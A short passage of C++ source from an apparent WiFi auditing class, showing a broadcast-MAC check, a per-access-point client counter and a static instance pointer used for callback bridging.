    bool isBroadcast(const uint8_t* mac) {
        return (mac[0] == 0xFF && mac[1] == 0xFF && mac[2] == 0xFF &&
                mac[3] == 0xFF && mac[4] == 0xFF && mac[5] == 0xFF);
    }

    uint16_t countClientsForAP(const uint8_t* bssid) {
        uint16_t count = 0;
        for (int i = 0; i < clientCount; i++) {
            if (memcmp(clients[i].apBssid, bssid, 6) == 0) count++;
        }
        return count;
    }
};

// Static instance pointer for callback bridging
WifiAudit* WifiAudit::_instance = nullptr;
